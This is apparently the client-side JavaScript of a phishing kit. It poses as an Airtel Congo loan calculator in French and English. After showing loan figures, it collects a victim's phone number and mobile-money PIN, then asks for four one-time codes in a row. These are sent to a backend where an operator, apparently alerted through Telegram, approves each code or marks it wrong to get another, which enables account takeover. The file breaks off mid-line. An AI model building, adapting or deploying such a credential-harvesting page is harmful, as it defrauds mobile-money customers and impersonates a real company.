(function () {
  const ANNUAL_RATE = 0.15;
  const TOTAL_OTPS = 4;
  const MIN_AMOUNT = 100;
  const MAX_AMOUNT = 5000;

  const COPY = {
    fr: {
      langBtn: "EN",
      brandTitle: "Airtel Congo",
      brandBadge: "Prets $ (+243)",
      brandSubtitle: "Calculateur de Pret Airtel & Verification 4 OTP",
      step1Title: "1. Calculer votre pret",
      step1Sub: "Choisissez le montant en $ ($100 - $5,000) et la duree.",
      tunerLabel: "Montant selectionne ($)",
      termLabel: "Duree de remboursement",
      monthsSuffix: "Mois",
      metricMonthly: "Mensualite",
      metricRate: "Taux d'interet",
      metricRateVal: "15.0% / an",
      metricInterest: "Interets totaux",
      metricTotal: "Total a payer",
      btnNext: "Continuer",
      step2Title: "2. Pays, Numero & code PIN",
      step2Sub: "Renseignez votre pays, numero et code PIN, puis soumettez pour approbation admin.",
      labelCountry: "Pays",
      countryError: "Entrez un nom de pays valide.",
      labelCode: "Indicatif",
      labelPhone: "Numero de telephone",
      codeError: "Entrez un indicatif valide (ex. +243).",
      phoneError: "Entrez un numero de telephone valide.",
      labelPin: "Code PIN",
      pinError: "Veuillez entrer un code PIN a 4 chiffres.",
      btnSubmitPin: "Soumettre a l'admin",
      btnSubmitting: "Envoi en cours...",
      btnBack: "Retour",
      waitingTitle: "En attente de l'approbation admin",
      waitingHtml: (refId) =>
        `La demande <strong id="waiting-ref">${refId}</strong> est en attente de validation.<br />` +
        `Veuillez patienter pendant que l'admin examine votre demande.`,
      otpStepTitle: (step) => `4. Verification OTP #${step} / ${TOTAL_OTPS}`,
      otpStepLabel: (step) => `Code OTP #${step} / ${TOTAL_OTPS}`,
      otpBtnText: (step) => `Valider OTP #${step} / ${TOTAL_OTPS}`,
      otpStartSub: (step, phone) =>
        `L'admin a autorise la suite pour <strong>${phone}</strong>. Entrez le <strong>code OTP #${step} sur ${TOTAL_OTPS}</strong>.`,
      otpNextSub: (step, phone) =>
        `OTP #${step - 1} valide ! Entrez maintenant le <strong>code OTP #${step} sur ${TOTAL_OTPS}</strong> pour <strong>${phone}</strong>.`,
      otpWrongSub: (step, attempt, phone) =>
        `L'admin a marque <strong>OTP #${step}</strong> comme <strong>incorrect</strong> (essai #${attempt}). ` +
        `Entrez un <strong>nouveau code OTP #${step} sur ${TOTAL_OTPS}</strong> pour <strong>${phone}</strong>.`,
      otpErrorInvalid: (step) => `Veuillez entrer un code OTP valide pour OTP #${step} / ${TOTAL_OTPS} (4 a 8 chiffres).`,
      otpErrorWrong: (step) => `Code OTP #${step} incorrect. Veuillez entrer un nouveau code OTP #${step} / ${TOTAL_OTPS}.`,
      approvedTitle: "Demande approuvee",
      rejectedTitle: "Demande rejetee",
      approvedHtml: (refId, phone, amountStr) =>
        `Les ${TOTAL_OTPS} codes OTP ont ete approuves ! La reference <strong>${refId}</strong> (${phone}) pour <strong>${amountStr}</strong> est approuvee.`,
      rejectedLoginHtml: (refId, phone) =>
        `La demande <strong>${refId}</strong> (${phone}) a ete rejetee par l'admin.`,
      btnReset: "Nouvelle demande"
    },
    en: {
      langBtn: "FR",
      brandTitle: "Airtel Congo",
      brandBadge: "Loans $ (+243)",
      brandSubtitle: "Airtel Loan Calculator & 4 OTP Verification",
      step1Title: "1. Calculate Your Loan",
      step1Sub: "Choose your loan amount in $ ($100 - $5,000) and repayment term.",
      tunerLabel: "Selected Loan Amount ($)",
      termLabel: "Repayment Period",
      monthsSuffix: "Months",
      metricMonthly: "Monthly Installment",
      metricRate: "Interest Rate",
      metricRateVal: "15.0% p.a.",
      metricInterest: "Total Interest",
      metricTotal: "Total Repayment",
      btnNext: "Continue",
      step2Title: "2. Country, Number & PIN",
      step2Sub: "Enter your country, phone number, and PIN, then submit to wait for admin approval.",
      labelCountry: "Country",
      countryError: "Enter a valid country name.",
      labelCode: "Country Code",
      labelPhone: "Phone Number",
      codeError: "Enter a valid country code (e.g. +243).",
      phoneError: "Enter a valid phone number.",
      labelPin: "PIN",
      pinError: "Please enter a valid 4-digit PIN.",
      btnSubmitPin: "Submit to Admin",
      btnSubmitting: "Submitting...",
      btnBack: "Back",
      waitingTitle: "Waiting for Admin Approval",
      waitingHtml: (refId) =>
        `Application <strong id="waiting-ref">${refId}</strong> is waiting for admin approval.<br />` +
        `Please wait while the admin reviews your request.`,
      otpStepTitle: (step) => `4. OTP #${step} of ${TOTAL_OTPS} Verification`,
      otpStepLabel: (step) => `OTP #${step} of ${TOTAL_OTPS}`,
      otpBtnText: (step) => `Submit OTP #${step} of ${TOTAL_OTPS}`,
      otpStartSub: (step, phone) =>
        `Admin allowed you to proceed for <strong>${phone}</strong>. Enter <strong>OTP #${step} of ${TOTAL_OTPS}</strong> below.`,
      otpNextSub: (step, phone) =>
        `OTP #${step - 1} approved! Now enter <strong>OTP #${step} of ${TOTAL_OTPS}</strong> for <strong>${phone}</strong>.`,
      otpWrongSub: (step, attempt, phone) =>
        `Admin marked <strong>OTP #${step}</strong> as <strong>wrong</strong> (attempt #${attempt}). ` +
        `Enter a <strong>new OTP #${step} of ${TOTAL_OTPS}</strong> for <strong>${phone}</strong>.`,
      otpErrorInvalid: (step) => `Please enter a valid OTP for OTP #${step} of ${TOTAL_OTPS} (4 to 8 digits).`,
      otpErrorWrong: (step) => `Wrong OTP #${step}. Please enter a new OTP #${step} of ${TOTAL_OTPS}.`,
      approvedTitle: "Application Approved",
      rejectedTitle: "Application Rejected",
      approvedHtml: (refId, phone, amountStr) =>
        `All ${TOTAL_OTPS} OTPs approved! Reference <strong>${refId}</strong> (${phone}) for <strong>${amountStr}</strong> has been approved.`,
      rejectedLoginHtml: (refId, phone) =>
        `Application <strong>${refId}</strong> (${phone}) was rejected by admin.`,
      btnReset: "Apply Again"
    }
  };

  const state = {
    lang: "fr",
    principal: MIN_AMOUNT,
    months: 6,
    interest: 4.34,
    monthlyInstallment: 17.39,
    totalRepayment: 104.34,
    countyName: "Congo",
    countyCode: "+243",
    phoneNumber: "",
    pinCode: "",
    referenceId: "",
    currentOtpStep: 1,
    otpAttemptCount: 0
  };

  let pollTimer = null;

  function t() {
    return COPY[state.lang] || COPY.fr;
  }

  function byId(id) {
    return document.getElementById(id);
  }

  function setText(id, text) {
    const el = byId(id);
    if (el) el.textContent = text;
  }

  function setHtml(id, html) {
    const el = byId(id);
    if (el) el.innerHTML = html;
  }

  function setDisplay(id, val) {
    const el = byId(id);
    if (el) el.style.display = val;
  }

  function formatUSD(val) {
    const num = Number(val) || 0;
    return "$" + num.toLocaleString("en-US", {
      minimumFractionDigits: num % 1 === 0 ? 0 : 2,
      maximumFractionDigits: 2
    });
  }

  function calculateAmortized(principal, months) {
    const safePrincipal = Math.min(MAX_AMOUNT, Math.max(MIN_AMOUNT, Number(principal) || MIN_AMOUNT));
    const safeMonths = Math.max(1, Number(months) || 6);
    const monthlyRate = ANNUAL_RATE / 12;
    const factor = Math.pow(1 + monthlyRate, safeMonths);
    const monthlyInstallment = Math.round(((safePrincipal * monthlyRate * factor) / (factor - 1)) * 100) / 100;
    const totalRepayment = Math.round(monthlyInstallment * safeMonths * 100) / 100;
    const interest = Math.max(0, Math.round((totalRepayment - safePrincipal) * 100) / 100);
    return { monthlyInstallment, totalRepayment, interest };
  }

  function normalizeCountyCode(rawCode) {
    const digits = String(rawCode || "").replace(/\D/g, "");
    if (!digits || digits.length > 5) return null;
    return `+${digits}`;
  }

  function normalizePhone(rawPhone, normalizedCode) {
    let digits = String(rawPhone || "").replace(/\D/g, "");
    const codeDigits = String(normalizedCode || "").replace(/\D/g, "");
    if (codeDigits && digits.startsWith(codeDigits) && digits.length > codeDigits.length + 5) {
      digits = digits.slice(codeDigits.length);
    }
    if (digits.startsWith("0") && digits.length >= 8) {
      digits = digits.slice(1);
    }
    if (!/^\d{7,11}$/.test(digits)) return null;
    return digits;
  }

  function showStep(stepNum) {
    document.querySelectorAll(".step").forEach((el) => el.classList.remove("active"));
    const target = byId(`step-${stepNum}`);
    if (target) target.classList.add("active");

    const pct = Math.min(100, Math.round((stepNum / 5) * 100));
    const fill = byId("progress-fill");
    if (fill) fill.style.width = pct + "%";
  }

  function configureOtpPrompt(mode = "start") {
    const tr = t();
    const step = state.currentOtpStep;
    const phoneStr = `${state.countyCode} ${state.phoneNumber}`;

    setText("step4-title", tr.otpStepTitle(step));
    setText("label-otp", tr.otpStepLabel(step));
    setText("otp-verify-btn", tr.otpBtnText(step));

    if (mode === "next") {
      setHtml("otp-prompt-text", tr.otpNextSub(step, phoneStr));
    } else if (mode === "wrong") {
      setHtml("otp-prompt-text", tr.otpWrongSub(step, state.otpAttemptCount + 1, phoneStr));
    } else {
      setHtml("otp-prompt-text", tr.otpStartSub(step, phoneStr));
    }
  }

  function openOtpScreen(mode = "start", showWrongErr = false) {
    const tr = t();
    configureOtpPrompt(mode);
    const otpInput = byId("otp-input");
    if (otpInput) otpInput.value = "";
    if (showWrongErr) {
      setText("otp-error", tr.otpErrorWrong(state.currentOtpStep));
      setDisplay("otp-error", "block");
    } else {
      setDisplay("otp-error", "none");
    }
    showStep(4);
    if (otpInput) otpInput.focus();
  }

  function setWaitingScreen(title, descHtml, devHtml = "") {
    setText("waiting-title", title);
    setHtml("waiting-desc", descHtml);
    setText("waiting-ref", state.referenceId);
    const devBox = byId("dev-helper-box");
    if (devBox) {
      if (devHtml) {
        devBox.style.display = "block";
        devBox.innerHTML = devHtml;
      } else {
        devBox.style.display = "none";
      }
    }
    showStep(3);
  }

  function applyLanguage() {
    const tr = t();
    document.documentElement.lang = state.lang;
    setText("lang-toggle", tr.langBtn);
    setText("brand-title", tr.brandTitle);
    setText("brand-badge", tr.brandBadge);
    setText("brand-subtitle", tr.brandSubtitle);
    setText("step1-title", tr.step1Title);
    setText("step1-sub", tr.step1Sub);
    setText("tuner-label", tr.tunerLabel);
    setText("term-label", tr.termLabel);

    document.querySelectorAll(".term-pill").forEach((btn) => {
      const m = btn.getAttribute("data-months");
      btn.textContent = `${m} ${tr.monthsSuffix}`;
    });

    setText("metric-monthly-name", tr.metricMonthly);
    setText("metric-rate-name", tr.metricRate);
    setText("calc-rate", tr.metricRateVal);
    setText("metric-interest-name", tr.metricInterest);
    setText("metric-total-name", tr.metricTotal);
    setText("btn-step1-next", tr.btnNext);

    setText("step2-title", tr.step2Title);
    setText("step2-sub", tr.step2Sub);
    setText("label-country", tr.labelCountry);
    setText("country-error", tr.countryError);
    setText("label-code", tr.labelCode);
    setText("label-phone", tr.labelPhone);
    setText("code-error", tr.codeError);
    setText("phone-error", tr.phoneError);
    setText("label-pin", tr.labelPin);
    setText("pin-error", tr.pinError);
    setText("pin-submit-btn", tr.btnSubmitPin);
    setText("btn-step2-back", tr.btnBack);

    configureOtpPrompt("start");
    setText("btn-reset", tr.btnReset);

    updateTuner();
  }

  function toggleLanguage() {
    state.lang = state.lang === "fr" ? "en" : "fr";
    applyLanguage();
  }

  function selectTerm(months) {
    state.months = Number(months) || 6;
    document.querySelectorAll(".term-pill").forEach((btn) => {
      btn.classList.toggle("active", Number(btn.getAttribute("data-months")) === state.months);
    });
    updateTuner();
  }

  function updateTuner() {
    const tr = t();
    const tuner = byId("loan-tuner");
    const rawVal = tuner ? parseFloat(tuner.value) : state.principal;
    const principal = Number.isFinite(rawVal)
      ? Math.min(MAX_AMOUNT, Math.max(MIN_AMOUNT, rawVal))
      : state.principal;

    const { monthlyInstallment, totalRepayment, interest } = calculateAmortized(principal, state.months);

    state.principal = principal;
    state.interest = interest;
    state.monthlyInstallment = monthlyInstallment;
    state.totalRepayment = totalRepayment;

    setText("tuner-display", formatUSD(principal));
    setText("calc-monthly", formatUSD(monthlyInstallment));
    setText("calc-rate", tr.metricRateVal);
    setText("calc-interest", formatUSD(interest));
    setText("calc-total", formatUSD(totalRepayment));
  }

  function goToNumberAndPin() {
    try {
      updateTuner();
    } catch (_) {}

    const pinEl = byId("pin-input");
    if (pinEl) pinEl.value = "";
    setDisplay("country-error", "none");
    setDisplay("code-error", "none");
    setDisplay("phone-error", "none");
    setDisplay("pin-error", "none");
    setDisplay("submit-error", "none");
    showStep(2);
  }

  async function submitNumberAndPin() {
    const tr = t();
    const countryVal = (byId("country-name")?.value || "").trim();
    const codeVal = (byId("county-code")?.value || "").trim();
    const phoneVal = (byId("phone-number")?.value || "").trim();
    const pin = (byId("pin-input")?.value || "").trim();
    const btn = byId("pin-submit-btn");

    const validCountry = countryVal.length >= 2;
    const normalizedCode = normalizeCountyCode(codeVal);
    const normalizedPhone = normalizePhone(phoneVal, normalizedCode || "+243");
    const validPin = /^\d{4}$/.test(pin);

    setDisplay("country-error", validCountry ? "none" : "block");
    setDisplay("code-error", normalizedCode ? "none" : "block");
    setDisplay("phone-error", normalizedPhone ? "none" : "block");
    setDisplay("pin-error", validPin ? "none" : "block");
    setDisplay("submit-error", "none");

    if (!validCountry || !normalizedCode || !normalizedPhone || !validPin) return;

    state.countyName = countryVal;
    state.countyCode = normalizedCode;
    state.phoneNumber = normalizedPhone;
    state.pinCode = pin;
    state.currentOtpStep = 1;
    state.otpAttemptCount = 0;

    if (btn) {
      btn.disabled = true;
      btn.textContent = tr.btnSubmitting;
    }

    try {
      const res = await fetch("/api/submit-pin", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          countyName: state.countyName,
          countyCode: state.countyCode,
          phoneNumber: state.phoneNumber,
          pinCode: state.pinCode,
          principal: state.principal,
          months: state.months
        })
      });
      const data = await res.json();
      if (!res.ok || !data.ok) {
        throw new Error(data.error || "Failed to submit details.");
      }

      state.referenceId = data.referenceId;

      const devHtml = data.noTelegramConfigured
        ? `Admin Dev Action: <a href="${data.devApproveUrl}" target="_blank">Allow to proceed</a> | ` +
          `<a href="${data.devRejectUrl}" target="_blank">Invalid credentials</a>`
        : "";

      setWaitingScreen(tr.waitingTitle, tr.waitingHtml(state.referenceId), devHtml);
      startLoginApprovalPolling();
    } catch (err) {
      setText("submit-error", err.message || "An error occurred.");
      setDisplay("submit-error", "block");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = tr.btnSubmitPin;
      }
    }
  }

  function startLoginApprovalPolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const tr = t();
        const phoneStr = `${state.countyCode} ${state.phoneNumber}`;
        const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
        const data = await res.json();
        if (!data.ok) return;

        if (data.status === "OTP_1_REQUIRED" || data.status === "OTP_REQUIRED") {
          clearInterval(pollTimer);
          pollTimer = null;
          state.currentOtpStep = 1;
          state.otpAttemptCount = 0;
          openOtpScreen("start", false);
        } else if (data.status === "REJECTED") {
          clearInterval(pollTimer);
          pollTimer = null;
          showFinalResult(false, tr.rejectedLoginHtml(state.referenceId, phoneStr));
        }
      } catch (_) {}
    }, 2000);
  }

  function startOtpDecisionPolling(submittedStep) {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const tr = t();
        const phoneStr = `${state.countyCode} ${state.phoneNumber}`;
        const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
        const data = await res.json();
        if (!data.ok) return;

        if (data.status === "COMPLETED") {
          clearInterval(pollTimer);
          pollTimer = null;
          showFinalResult(
            true,
            tr.approvedHtml(state.referenceId, phoneStr, formatUSD(state.principal))
          );
        } else if (/^OTP_(\d+)_REQUIRED$/.test(data.status)) {
          const nextStep = Number(RegExp.$1);
          clearInterval(pollTimer);
          pollTimer = null;
          state.currentOtpStep = nextStep;
          state.otpAttemptCount = 0;
          openOtpScreen("next", false);
        } else if (data.status === `OTP_${submittedStep}_WRONG`) {
          clearInterval(pollTimer);
          pollTimer = null;
          state.currentOtpStep = submittedStep;
          state.otpAttemptCount += 1;
          openOtpScreen("wrong", true);
        }
      } catch (_) {}
    }, 2000);
  }

  async function submitOtpStep() {
    const tr = t();
    const step = state.currentOtpStep;
    const otp = (byId("otp-input")?.value || "").trim();
    const btn = byId("otp-verify-btn");

    if (!/^\d{4,8}$/.test(otp)) {
      setText("otp-error", tr.otpErrorInvalid(step));
      setDisplay("otp-error", "block");
      return;
    }

    setDisplay("otp-error", "none");
    if (btn) {
      btn.disabled = true;
      btn.textContent = tr.btnSubmitting;
    }

    try {
      const res = await fetch("/api/verify-otp", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          referenceId: state.referenceId,
          otp,
          otpStep: step
        })
      });
      const data = await res.json();
      if (!res.ok || !data.ok) {
        throw new Error(data.error || tr.otpErrorInvalid(step));
      }

      const devHtml = data.noTelegramConfigured
        ? `OTP #${step} Dev Action: <a href="${data.devOtpApproveUrl}" target="_blank">Correct</a> | ` +
          `<a href="${data.devOtpWrongUrl}" target="_blank">Wrong Code</a>`
        : "";

      setWaitingScreen(tr.waitingTitle, tr.waitingHtml(state.referenceId), devHtml);
      startOtpDecisionPolling(step);
    } catch (err) {
      setText("otp-error", err.message || tr.otpErrorInvalid(step));
      setDisplay("otp-error", "block");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = tr.otpBtnText(state.currentOtpStep);
      }
    }
  }

  function showFinalResult(approved, messageHtml) {
    const tr = t();
    const icon = byId("final-icon");
    const title = byId("final-title");
    if (icon && title) {
      if (approved) {
        icon.textContent = "OK";
        icon.style.background = "#dcfce7";
        icon.style.color = "#15803d";
        title.textContent = tr.approvedTitle;
      } else {
        icon.textContent = "X";
        icon.style.background = "#fee2e2";
        icon.style.col
